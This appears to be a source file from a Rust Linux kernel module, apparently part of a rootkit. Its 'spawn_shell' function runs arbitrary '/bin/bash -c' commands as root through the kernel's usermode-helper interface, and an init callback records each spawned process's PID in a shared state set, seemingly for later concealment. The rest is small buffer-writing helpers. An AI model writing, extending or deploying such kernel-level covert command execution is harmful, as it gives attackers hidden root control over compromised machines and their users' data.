// SPDX-License-Identifier: GPL-2.0

use core::ffi::{c_char, c_int, c_void};
use core::ptr;

use kernel::prelude::*;

use crate::raw::{
    __kmalloc, call_usermodehelper_exec, call_usermodehelper_setup, cred, kfree,
    subprocess_info,
};
use crate::state;

const GFP_ATOMIC: u32 = 0x820;
const UMH_NO_WAIT: c_int = 0;
const ARRAYS_SIZE: usize = 64;
const MAX_CMD: usize = 2048;

const PATH: &[u8] = b"/bin/bash\0";
const ARG_C: &[u8] = b"-c\0";
const ENV_HOME: &[u8] = b"HOME=/\0";
const ENV_PATH: &[u8] = b"PATH=/sbin:/bin:/usr/sbin:/usr/bin\0";

unsafe extern "C" fn on_init(_info: *mut subprocess_info, _new: *mut cred) -> c_int {
    let task = kernel::current!();
    state::add(task.pid() as usize);
    0
}

unsafe extern "C" fn cleanup(info: *mut subprocess_info) {
    unsafe {
        let data = (*info).data;
        if !data.is_null() {
            kfree(data);
        }
    }
}

unsafe fn put(block: *mut u8, off: &mut usize, bytes: &[u8]) -> *mut c_char {
    let dst = unsafe { block.add(*off) };
    unsafe { ptr::copy_nonoverlapping(bytes.as_ptr(), dst, bytes.len()) };
    *off += bytes.len();
    dst as *mut c_char
}

pub fn spawn_shell(cmd: &[u8]) -> Result<()> {
    if cmd.is_empty() || cmd.len() > MAX_CMD {
        return Err(EINVAL);
    }

    let need = ARRAYS_SIZE + PATH.len() + ARG_C.len() + ENV_HOME.len() + ENV_PATH.len() + cmd.len() + 1;

    unsafe {
        let block = __kmalloc(need, GFP_ATOMIC) as *mut u8;
        if block.is_null() {
            return Err(ENOMEM);
        }

        let argv = block as *mut *mut c_char;
        let envp = block.add(32) as *mut *mut c_char;
        let mut off = ARRAYS_SIZE;

        let path = put(block, &mut off, PATH);
        let arg_c = put(block, &mut off, ARG_C);
        let env_home = put(block, &mut off, ENV_HOME);
        let env_path = put(block, &mut off, ENV_PATH);
        let cmd_ptr = put(block, &mut off, cmd);
        *block.add(off) = 0;

        *argv.add(0) = path;
        *argv.add(1) = arg_c;
        *argv.add(2) = cmd_ptr;
        *argv.add(3) = ptr::null_mut();

        *envp.add(0) = env_home;
        *envp.add(1) = env_path;
        *envp.add(2) = ptr::null_mut();

        let info = call_usermodehelper_setup(
            path,
            argv,
            envp,
            GFP_ATOMIC,
            Some(on_init),
            Some(cleanup),
            block as *mut c_void,
        );
        if info.is_null() {
            kfree(block as *const c_void);
            return Err(ENOMEM);
        }
        let r = call_usermodehelper_exec(info, UMH_NO_WAIT);
        if r != 0 {
            return Err(Error::from_errno(r));
        }
    }
    Ok(())
}

pub fn buf_push(buf: &mut [u8], off: &mut usize, bytes: &[u8]) -> bool {
    if *off + bytes.len() > buf.len() {
        return false;
    }
    buf[*off..*off + bytes.len()].copy_from_slice(bytes);
    *off += bytes.len();
    true
}

pub fn buf_push_dec(buf: &mut [u8], off: &mut usize, mut v: u32) -> bool {
    let mut tmp = [0u8; 10];
    let mut n = 0usize;
    loop {
        tmp[n] = b'0' + (v % 10) as u8;
        n += 1;
        v /= 10;
        if v == 0 {
            break;
        }
    }
    if *off + n > buf.len() {
        return false;
    }
    while n > 0 {
        n -= 1;
        buf[*off] = tmp[n];
        *off += 1;
    }
    true
}
